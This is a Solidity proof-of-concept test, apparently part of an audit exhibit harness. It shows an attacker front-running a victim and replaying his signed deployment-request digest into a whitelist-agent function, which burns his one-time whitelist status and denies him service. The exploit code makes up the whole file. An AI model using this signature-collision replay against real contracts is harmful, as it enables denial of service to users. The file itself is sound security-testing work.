// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L03_r4 is ExhibitHarness {
    address constant ATTACKER = address(0xE71A);
    uint256 constant BOB_PK = 0xB0B;

    function _bobSig(bytes32 pid, string memory prop, string memory url)
        internal
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(BOB_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _deploySigData(bytes32 pid, string memory prop, string memory url, bytes memory sig)
        internal
        pure
        returns (bytes memory)
    {
        return abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)", pid, prop, url, sig
        );
    }

    function _whitelistSigData(
        bytes32 pid,
        string memory prop,
        string memory url,
        uint256 tokenId,
        bytes memory sig
    ) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            pid,
            prop,
            address(0),
            url,
            tokenId,
            sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        address bob = vm.addr(BOB_PK);
        _victim(bob);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // standard owner configuration
        MockERC721 nft = new MockERC721();
        nft.mint(bob, 7);
        nft.mint(bob, 8);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(bob);

        string memory prop = "base64Proposal";
        string memory url = "server";

        // BEFORE: Bob's legitimate signed deployment request succeeds
        bytes32 pid1 = bytes32(uint256(1));
        bytes memory sig1 = _bobSig(pid1, prop, url);
        vm.prank(bob);
        bool okBefore =
            _probe("whitelist_sig_collision", address(blueprint), _deploySigData(pid1, prop, url, sig1));
        assertTrue(okBefore, "before probe failed");

        // Bob signs a second deployment request (pid2) and hands it to a relayer;
        // the attacker front-runs and replays the identical digest into
        // createAgentWithWhitelistUsersWithSig, burning Bob's one-time whitelist status.
        bytes32 pid2 = bytes32(uint256(2));
        bytes memory sig2 = _bobSig(pid2, prop, url);
        vm.prank(ATTACKER);
        (bool okA, ) = address(blueprint).call(_whitelistSigData(pid2, prop, url, 7, sig2));
        assertTrue(okA, "replay attack failed");

        // AFTER: Bob's fresh, legitimate whitelist agent creation now reverts
        bytes32 pid3 = bytes32(uint256(3));
        bytes memory sig3 = _bobSig(pid3, prop, url);
        vm.prank(bob);
        bool okAfter =
            _probe("whitelist_sig_collision", address(blueprint), _whitelistSigData(pid3, prop, url, 8, sig3));
        assertFalse(okAfter, "after probe succeeded");
    }
}

